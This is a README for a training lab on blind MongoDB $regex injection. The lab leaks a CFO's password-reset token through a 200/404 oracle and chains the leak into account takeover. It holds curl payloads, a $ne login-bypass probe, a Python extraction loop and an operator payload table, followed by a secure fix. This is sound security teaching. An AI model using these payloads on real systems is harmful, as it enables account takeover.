# Lab 07: NoSQL Injection (Password Reset Token Oracle)

- **Vulnerability Category**: NoSQL Injection (blind MongoDB operator injection via `$regex`)
- **Difficulty**: Intermediate
- **Tech Stack**: Node.js 20 + Express + EJS + MongoDB 7 + Bcrypt
- **Roadmap Category**: 13 — NoSQL Injection
- **Docker Profile**: `nosql-02`

---

## 📖 Scenario Overview

**Meridian Labs** fixed its login after the first security audit. The sign-in
endpoint now type-checks input, finds the account by email only, and verifies the
password with bcrypt. The `$ne` login bypass from lab 01 no longer works.

But the password-reset flow was never reviewed. The reset page calls a legacy
password-policy endpoint that looks up the submitted reset token directly in
MongoDB:

```js
const user = await users.findOne({
  resetToken: token,
  resetTokenExpiresAt: { $gt: new Date() },
});
```

The endpoint returns the password policy when the token is valid and `404` when
it is not. That difference is a blind oracle. By sending a token object such as
`{"$regex": "^a"}`, an attacker can ask the database whether any active reset
token starts with `a`.

Your target is the company's CFO, **Dr. Alex Mercer** (`alex.mercer@meridian.io`).
Can you leak the CFO's reset token one character at a time, reset the password,
and enter the executive dashboard?

---

## 🧠 The Root Cause (Developer Mindset)

The vulnerable handler in `app/server.js` is:

```js
const user = await users.findOne({
  resetToken: token,
  resetTokenExpiresAt: { $gt: new Date() },
});
```

Nothing is wrong with querying a token. The bug is that `token` is allowed to be
an object instead of a string. MongoDB treats an object with a `$`-prefixed key
as a query operator, so this JSON body:

```json
{
  "token": { "$regex": "^a" }
}
```

becomes a predicate meaning:

```text
Find a document whose resetToken matches the regular expression ^a
and whose resetTokenExpiresAt is in the future.
```

### Why the oracle works

The reset page needs to tell the user whether the link is still valid before it
shows the new-password form. The endpoint's contract is:

| Oracle result | Meaning |
|---|---|
| `200 { "valid": true, "policy": ... }` | An active reset token matches the supplied expression |
| `404 { "valid": false }` | No active token matches |

Because the attacker controls the regex, each request answers one yes/no
question about the stored token. For a 32-character hexadecimal token, an
attacker needs at most `32 × 16 = 512` requests to recover the whole value.

Token entropy does not help here. Even a 128-bit token is recoverable if the
application provides a prefix oracle and does not rate-limit it.

### Why the reset mutation itself is safe

The final reset endpoint deliberately type-checks all fields:

```js
if (
  typeof token !== "string" ||
  typeof password !== "string" ||
  typeof confirmPassword !== "string"
) {
  return renderReset(res, { error: "Invalid request.", status: 400 });
}
```

That means `token[$ne]=anything` cannot bypass the reset. The attacker must leak
the real token through the oracle. This mirrors real applications where one
legacy read endpoint was overlooked while the write endpoint had validation.

### Why the login is not the bug

Both modes use the fixed login flow:

```js
const user = await users.findOne({ email: normalizedEmail });
const hash = user && user.password_hash ? user.password_hash : DUMMY_HASH;
const passwordMatches = bcrypt.compareSync(password, hash);
```

The exploit verifies this by sending the old `password[$ne]` payload and
expecting `401` before it attacks the reset flow. The lab demonstrates that
fixing one endpoint does not make the whole application safe.

---

## 📚 Real-World Background: Rocket.Chat 3.12.1

This lab is modeled on the NoSQL injection chain described by SonarSource in
[NoSQL Injections in Rocket.Chat 3.12.1](https://www.sonarsource.com/blog/nosql-injections-in-rocket-chat/).

The vulnerable Rocket.Chat method was roughly:

```js
getPasswordPolicy(params) {
  const user = Users.findOne({
    "services.password.reset.token": params.token,
  });

  if (!user && !Meteor.userId()) {
    throw new Meteor.Error("error-invalid-user", "Invalid user");
  }

  return passwordPolicy.getPasswordPolicy();
}
```

It was unauthenticated, passed `params.token` straight into a MongoDB query, and
returned a different response when a token matched. The attacker requested a
reset for a known account, used `$regex` to leak the token prefix by prefix, then
completed the legitimate reset flow and took over the account.

The same pattern appears in many applications:

- password reset tokens
- email verification tokens
- invite codes
- OTP codes
- API keys
- "find by token" or "validate code" endpoints

The injection class is not extinct. It moves to whichever endpoint still trusts
the shape of user input.

---

## ⚡ Exploitation Walkthrough (Hacker Mindset)

### Step 1: Explore the product

```text
http://127.0.0.1:8081
```

Use the demo account shown on the sign-in page:

```text
robin.vance@meridian.io
attacker123
```

The attacker's Starter dashboard does not contain the CFO's flag or production
API key.

### Step 2: Confirm the login is already fixed

Try the old lab 01 payload:

```bash
curl -i -X POST http://127.0.0.1:8081/login \
  -d 'email=alex.mercer@meridian.io' \
  -d 'password[$ne]=anything'
```

The response is `401`. The login endpoint is no longer the attack surface.

### Step 3: Request a password reset for the CFO

```bash
curl -i -X POST http://127.0.0.1:8081/forgot-password \
  -d 'email=alex.mercer@meridian.io'
```

The application always returns the same generic message:

> If an account exists for that email, a password reset link has been sent.

The token is stored in MongoDB but is never displayed, returned, or logged.

In a real deployment, the user would receive an email like this:

```text
From: Meridian Security <security@meridian.io>
To: alex.mercer@meridian.io
Subject: Reset your Meridian password

Hi Alex,

We received a request to reset the password for your Meridian account.
Use the link below within 15 minutes:

http://localhost:8081/reset-password?token=<32-character-lowercase-hex-token>

If you did not request this, you can safely ignore this email.

— The Meridian Security Team
```

The lab simulates email delivery: it does not send this message, and it does
not print or return the token. The email is shown here only to explain where
the `/reset-password?token=...` link comes from. To solve the lab, recover the
token through the oracle.

### Step 4: Confirm the oracle

The reset page calls:

```text
POST /api/password-policy
Content-Type: application/json

{ "token": "..." }
```

Send an object instead of a string:

```bash
curl -i -X POST http://127.0.0.1:8081/api/password-policy \
  -H 'Content-Type: application/json' \
  -d '{"token":{"$regex":"^a"}}'
```

- `200` means a valid reset token starts with `a`
- `404` means it does not

Try each hexadecimal character in turn to recover the first character, then
continue with the known prefix:

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  -X POST http://127.0.0.1:8081/api/password-policy \
  -H 'Content-Type: application/json' \
  -d '{"token":{"$regex":"^a"}}'
```

### Step 5: Extract the token

The included verifier automates the extraction:

```bash
python labs/13-nosql-injection/nosql-02-reset-token-oracle/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

It performs these steps:

1. Detects the lab mode from the `X-Lab-Mode` response header.
2. Confirms a normal wrong password is rejected.
3. Confirms the demo attacker login still works.
4. Confirms the old `password[$ne]` login bypass is blocked.
5. Requests a reset for the CFO.
6. Probes the oracle with `{"$regex": "^"}`.
7. Extracts the 32-character token one hex digit at a time.
8. Resets the CFO password with the leaked token.
9. Signs in as the CFO and reads the flag and API key.

The extraction loop is conceptually:

```python
alphabet = "0123456789abcdef"
token = ""

for _ in range(32):
    for char in alphabet:
        response = session.post(
            f"{base_url}/api/password-policy",
            json={"token": {"$regex": f"^{token}{char}"}},
        )
        if response.status_code == 200:
            token += char
            break
    else:
        break
```

A minimal standalone extractor is included as `script.py`. It is intentionally
small and focused only on the oracle loop. It does not perform the full
takeover, and it is hardcoded to `http://localhost:8081`. It assumes a reset has
already been requested:

```bash
curl -s -X POST http://localhost:8081/forgot-password \
  -d 'email=alex.mercer@meridian.io'

python labs/13-nosql-injection/nosql-02-reset-token-oracle/script.py
```

Expected output:

```text
[+] Match: '8'  (added '8')
[+] Match: '80'  (added '0')
...
[+] Final token: '80af88832b430248e6f2548e244d54ac'
```

The token expires after 15 minutes. If `script.py` reports that no character
extended the prefix, confirm that the lab is in `MODE=vulnerable`, that a reset
was requested, and that the token has not expired. For a configurable URL or
Basic Auth, use `exploit.py` instead.

### Step 6: Reset and take over the account

With the recovered token, submit the reset form:

```bash
curl -i -X POST http://127.0.0.1:8081/reset-password \
  -d 'token=<leaked-token>' \
  -d 'password=N3w-Meridian-Pass!2026' \
  -d 'confirmPassword=N3w-Meridian-Pass!2026'
```

The server returns `302` to `/login?reset=1`. Sign in as
`alex.mercer@meridian.io` with the new password and open `/dashboard`.

Expected secrets:

- **API Key**: `sk_live_meridian_5e8b1d4c7a2f9e6b`
- **Flag**: `FLAG{nosql_r3s3t_t0k3n_0r4cl3}`

---

## 🔬 Operator Deep Dive: Which MongoDB Operators Work?

The vulnerable handler builds this query:

```js
const user = await users.findOne({
  resetToken: token,
  resetTokenExpiresAt: { $gt: new Date() },
});
```

The attacker controls only the **value** of `resetToken`, not the query object.
That shape determines which operators are reachable and which are useful.

| Payload | Question it asks | Useful for this lab? |
|---|---|---|
| `{"$regex":"^a"}` | Does a token start with `a`? | ✅ Yes — prefix extraction |
| `{"$regex":"^(0|1|2|3)"}` | Is the next character in this set? | ✅ Yes — group testing |
| `{"$gte":"8"}` | Is the token lexicographically ≥ `8`? | ✅ Yes — binary search |
| `{"$in":["<full-token>"]}` | Does the whole token equal one of these? | ⚠️ Exact-match only |
| `{"$ne":"x"}` | Is the token not `x`? | ⚠️ Existence/verification only |
| `{"$exists":true}` | Does an active token exist? | ⚠️ Existence only |
| `{"$type":"string"}` | Is the token a string? | ⚠️ Type check only |
| `{"$not":{"$regex":"^a"}}` | Does the token not start with `a`? | ⚠️ Inverse oracle, no gain |
| `{"$mod":[2,0]}` | Numeric modulo | ❌ Token is a string |
| `{"$size":32}` | Array length | ❌ Token is a string |
| `{"$all":[...]}` | Array contains all values | ❌ Token is a string |
| `{"$where":"..."}` | Server-side JavaScript | ❌ Top-level only |
| `{"$expr":{...}}` | Aggregation expression | ❌ Top-level only |
| `{"$or":[...]}` | Top-level OR | ❌ Top-level only |
| `{"$text":{...}}` | Text search | ❌ Top-level only |

### Why `$in` is not the right tool

`$in` checks whether the **entire field value** equals one of the listed values.
It is not a prefix or substring operator. This payload:

```json
{"token":{"$in":["a","b","c"]}}
```

asks “is the whole token exactly `a`, `b`, or `c`?” — not “does it start with
`a`, `b`, or `c`?”

The lab token is 32 lowercase hex characters:

```text
16^32 = 2^128 ≈ 3.4 × 10^38
```

Even with a few thousand candidates per request (Express's default JSON body
limit is 100 KB), exact brute force is infeasible. `$in` becomes interesting
for short OTPs, invite codes, and coupon codes, where the search space is small.

### `$in` with regex is rejected

MongoDB does not allow `$regex` operator expressions inside `$in`:

```json
{"token":{"$in":[{"$regex":"^a"},{"$regex":"^b"}]}}
```

It errors, and the vulnerable handler's catch block returns `404`. MongoDB does
support regex literals inside `$in` (`/^a/`), but a JSON body cannot express a
BSON regex literal, and this app uses `express.json()`. The field-level
equivalent is `$regex` alternation:

```json
{"token":{"$regex":"^(a|b|c)"}}
```

### Top-level operators are not reachable

`$where`, `$expr`, `$text`, `$or`, `$and`, `$nor`, `$jsonSchema`, and `$comment`
must be siblings of `resetToken` in the query object. The handler builds that
object itself; the attacker only supplies the value of `resetToken`. So these
operators never reach the query.

If the handler had spread the request body into the query, e.g.
`findOne({ ...req.body })`, then `$where`/`$expr` would be reachable and the lab
would be a different, more severe bug.

### Request-count comparison

| Strategy | Requests for a 32-character hex token |
|---|---|
| Linear `$regex` prefix scan | 512 worst case, ~272 average |
| `$regex` group testing | 128 |
| `$gte` binary search | 128 |
| `$in` exact brute force | Infeasible (`2^128` space) |

In practice, the linear `$regex` scan is the most reliable choice when several
users may have active reset tokens, because it follows one token's exact
prefix. Group testing and `$gte` binary search are faster but can become
ambiguous if multiple tokens are active.

In secure mode, every operator payload above is an object, so it is rejected
with `400` before MongoDB. The hashed lookup also removes the prefix oracle.

---

## 🛡️ How to Fix (The Secure Solution)

Switch `.env` to `MODE=secure` and rebuild:

```bash
make down LAB=nosql-02
make up LAB=nosql-02
```

The secure implementation in `app/server.js` makes four changes.

### 1. Enforce scalar types before the database

```js
if (typeof token !== "string") {
  return res.status(400).json({ valid: false, error: "Invalid request." });
}
```

An object, array, or operator-shaped value can no longer reach MongoDB. This
single check removes the oracle.

### 2. Store only a hash of the reset token

Vulnerable mode stores `resetToken` as plaintext. Secure mode stores
`resetTokenHash = sha256(token)` and queries by that hash:

```js
const user = await users.findOne({
  resetTokenHash: sha256(token),
  resetTokenExpiresAt: { $gt: new Date() },
});
```

If the database is exposed, a plaintext reset token can be used immediately.
A SHA-256 digest cannot be turned back into a working link. The raw token only
exists in the reset link delivered to the user.

### 3. Keep tokens one-time and short-lived

- 32 hex characters from `crypto.randomBytes(16)`
- 15-minute expiry
- A new request replaces the previous token
- The token fields are removed after a successful reset
- The reset endpoint rejects expired tokens

### 4. Return generic responses

- The forgot-password response is identical for known and unknown emails.
- The oracle response does not reveal whether the account exists.
- The reset form always gives a generic "invalid or expired" message.

Production hardening worth adding:

- Rate-limit `/forgot-password` and `/api/password-policy` by IP and account.
- Log repeated `$regex`, `$ne`, `$gt`, and `$where` keys as security signals.
- Invalidate existing sessions after a password reset.
- Alert on a single account requesting many reset links in a short window.

Defense-in-depth options:

- Add a schema validator (Zod, Joi, or a small hand-written guard) at every
  route boundary, not only at the login form.
- Reject request bodies that contain keys starting with `$` or containing `.`.
- If using Mongoose, `sanitizeFilter` can help, but it is not a substitute for
  type validation and a safe query design.
- Use `crypto.timingSafeEqual` if you ever compare tokens directly.
- Consider a dedicated token store with single-use semantics and an audit log.
- Add a WAF rule for operator-shaped JSON, but do not rely on it as the fix.

---

## 🚀 Running and Testing the Lab

### Automated verification (vulnerable)

```bash
make up LAB=nosql-02
make test LAB=nosql-02
```

Or directly:

```bash
python labs/13-nosql-injection/nosql-02-reset-token-oracle/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

### Test secure mode

```bash
# Set MODE=secure in .env, then:
make down LAB=nosql-02
make up LAB=nosql-02

python labs/13-nosql-injection/nosql-02-reset-token-oracle/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

In secure mode the oracle probe returns `400`, token extraction is skipped, the
reset-endpoint object probe is rejected, and the script reports
**EXPLOIT BLOCKED**.

### Reset the database

MongoDB data is stored in a named volume. To reseed from scratch:

```bash
make reset LAB=nosql-02
```

The app clears pending reset tokens and reseeds the demo accounts every time it
starts. Restarting the container is therefore enough to reset the challenge
state while keeping the MongoDB volume.

### Testing behind Nginx Basic Auth

If the public deployment is protected by Nginx Basic Auth, pass the credentials:

```bash
python labs/13-nosql-injection/nosql-02-reset-token-oracle/exploit.py \
  --url https://labwork.studynp.com \
  --basic-auth student:password \
  --expected-mode vulnerable
```

Otherwise, test against `http://127.0.0.1:8081` on the VPS, which bypasses the
reverse proxy.

---

## 🏗️ Architecture & Ports

```text
Browser / exploit.py
        |
        | HTTP :8081
        v
nosql02-app  (Node 20 + Express + EJS)
        |
        | mongodb://nosql02-db:27017/meridian
        v
nosql02-db   (MongoDB 7, internal only)
```

| Service | Container | Internal Port | Host Port | Role |
|---|---|---|---|---|
| Meridian web app | `nosql02-app` | 3000 | **8081** | Marketing site, login, reset flow, dashboard |
| MongoDB | `nosql02-db` | 27017 | none | Users, transactions, reset tokens |

No victim bot is required: the reset request and oracle are directly reachable
from the public web app.

---

## 📁 Lab Layout

```text
labs/13-nosql-injection/nosql-02-reset-token-oracle/
├── README.md
├── exploit.py
├── script.py
├── docker-compose.lab.yml
└── app/
    ├── Dockerfile
    ├── package.json
    ├── package-lock.json
    ├── server.js
    ├── public/style.css
    └── views/
        ├── landing.ejs
        ├── login.ejs
        ├── forgot-password.ejs
        ├── reset-password.ejs
        └── dashboard.ejs
```

---

## 🎯 Learning Outcomes

- How MongoDB query operators behave when user-controlled values are passed
  through without type validation
- How a `200`/`404` difference becomes a blind prefix oracle
- Why high-entropy tokens are not enough when an endpoint can test guesses
- How the query shape determines which MongoDB operators are reachable, and
  why `$in` is an exact-match operator rather than a prefix oracle
- How to chain a token leak into a full account takeover
- Why hashing reset tokens at rest limits the impact of a database leak
- Why a safe login does not make the rest of an application safe
- How to build a regression test that proves both the vulnerable and secure
  behaviors
